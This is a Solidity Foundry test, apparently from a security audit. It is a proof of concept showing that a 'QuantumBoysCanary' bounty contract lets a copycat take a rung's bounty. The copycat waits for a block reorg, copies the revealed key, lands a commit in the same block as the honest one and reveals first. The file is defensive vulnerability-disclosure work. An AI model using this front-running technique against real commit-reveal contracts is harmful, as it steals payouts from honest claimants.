// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {console2} from "forge-std/console2.sol";
import {QuantumBoysCanary} from "canary/QuantumBoysCanary.sol";

/// PoC: canary-commit-tie-reorg-front-run
///
/// The canary's NatSpec tells a claimant to send the key only after the commit is mined and then
/// to reveal "in any later block", and promises that copying a key out of someone else's reveal
/// gains nothing. But commits in the same block tie (`committedAt >= r.claimBlock` reverts
/// NotEarlier), and the first reveal wins a tie. If the block holding the honest commit is
/// reorged out after the key has been broadcast, the copycat can land its commit in the
/// replacement block next to the re-included honest commit, reveal first, and take the bounty.
///
/// The test models a reorg with a state snapshot: the "first" chain is rolled back to the fork
/// point and the replacement blocks are replayed. Two real-world cases give the same numbers:
///   - the honest reveal is mined one block after the commit, then a 2-block reorg drops both;
///   - the reveal is still pending when a 1-block reorg drops the commit block.
contract CanaryCommitTieReorgFrontRunPoC is Base {
    uint256 constant RUNG = 1;
    /// Blocks between the last kept block and the block the honest reveal first lands in.
    uint256 constant REORG_DEPTH = 2;

    address honest = makeAddr("honest rung breaker");
    address attacker = makeAddr("searcher who copies the key");

    struct Result {
        bool done;
        bool ok;
        bytes4 err;
    }

    function _tryReveal(address claimant) internal returns (bool ok, bytes4 err) {
        try canary.reveal(RUNG, canaryKey[RUNG], claimant) {
            ok = true;
        } catch (bytes memory reason) {
            err = bytes4(reason);
        }
    }

    /// The honest wallet does what the docs say: once the commit is mined, it sends the reveal
    /// in the first later block the contract accepts it (wallets simulate before sending).
    function _revealAsSoonAsAccepted(address claimant) internal returns (uint256 height) {
        for (uint256 i; i < 1000; ++i) {
            (bool ok, bytes4 err) = _tryReveal(claimant);
            if (ok) return vm.getBlockNumber();
            assertEq(err, QuantumBoysCanary.RevealTooEarly.selector, "unexpected reveal error");
            vm.roll(vm.getBlockNumber() + 1);
        }
        revert("honest reveal never accepted");
    }

    /// After the reorg both reveals race. The attacker is the block builder (or simply tips
    /// more), so in every block its reveal is ordered before the honest one.
    function _race() internal returns (Result memory a, Result memory h) {
        for (uint256 i; i < 1000 && !(a.done && h.done); ++i) {
            vm.roll(vm.getBlockNumber() + 1);
            if (!a.done) {
                (a.ok, a.err) = _tryReveal(attacker);
                a.done = a.ok || a.err != QuantumBoysCanary.RevealTooEarly.selector;
            }
            if (!h.done) {
                (h.ok, h.err) = _tryReveal(honest);
                h.done = h.ok || h.err != QuantumBoysCanary.RevealTooEarly.selector;
            }
        }
        assertTrue(a.done && h.done, "race did not settle");
    }

    function test_reorgedCommit_copycatTiesAndTakesTheBounty() public {
        _sellOut();
        boys.fundCanary(); // the sale sends the canary exactly 1 ETH; rung 1 holds 40%
        uint256 bounty = canary.rungInfo(RUNG).bounty;
        assertEq(bounty, 0.4 ether);

        bytes32 honestCommit = canary.commitmentFor(RUNG, canaryKey[RUNG], honest);
        bytes32 attackerCommit = canary.commitmentFor(RUNG, canaryKey[RUNG], attacker);

        // Fork point: the chain just before the honest commit's block.
        uint256 forkHeight = vm.getBlockNumber();
        uint256 forkState = vm.snapshotState();

        // ---- The chain everyone first sees ---------------------------------------------
        vm.roll(forkHeight + 1);
        canary.commit(honestCommit); // the honest commit is mined
        uint256 commitHeight = vm.getBlockNumber();
        uint256 revealHeight = _revealAsSoonAsAccepted(honest);
        assertEq(canary.rungInfo(RUNG).claimant, honest, "first chain: honest won");
        // From here on the key is public: it sat in the public mempool and in a block.

        // ---- A short reorg replaces the newest blocks -----------------------------------
        uint256 newHead = revealHeight - REORG_DEPTH; // last block that is kept
        vm.revertToState(forkState);
        bool honestCommitKept = newHead >= commitHeight;
        if (honestCommitKept) {
            vm.roll(commitHeight);
            canary.commit(honestCommit);
        }
        // First replacement block: the attacker, who now knows the key, lands its commit.
        // The orphaned honest commit goes back to the mempool and is re-included next to it.
        vm.roll(newHead + 1);
        canary.commit(attackerCommit);
        if (!honestCommitKept) canary.commit(honestCommit);

        (Result memory a, Result memory h) = _race();
        console2.log("honest commit mined in block", commitHeight);
        console2.log("honest reveal first accepted in block", revealHeight);
        console2.log("reorg keeps blocks up to", newHead);
        console2.log("after reorg: honest commit block", canary.commitBlock(honestCommit));
        console2.log("after reorg: attacker commit block", canary.commitBlock(attackerCommit));

        // ---- The bad outcome -------------------------------------------------------------
        assertEq(canary.commitBlock(attackerCommit), canary.commitBlock(honestCommit), "commits tie");
        assertTrue(a.ok, "attacker's reveal makes the rung fall");
        assertFalse(h.ok, "honest reveal rejected");
        assertEq(h.err, QuantumBoysCanary.NotEarlier.selector, "honest reveal: NotEarlier");

        vm.warp(vm.getBlockTimestamp() + canary.CONTEST_PERIOD());
        uint256 attackerBefore = attacker.balance;
        uint256 honestBefore = honest.balance;
        canary.payout(RUNG);

        assertEq(canary.rungInfo(RUNG).claimant, attacker);
        assertEq(attacker.balance - attackerBefore, bounty, "copycat is paid the whole bounty");
        assertEq(honest.balance, honestBefore, "the real breaker gets nothing");
    }
}
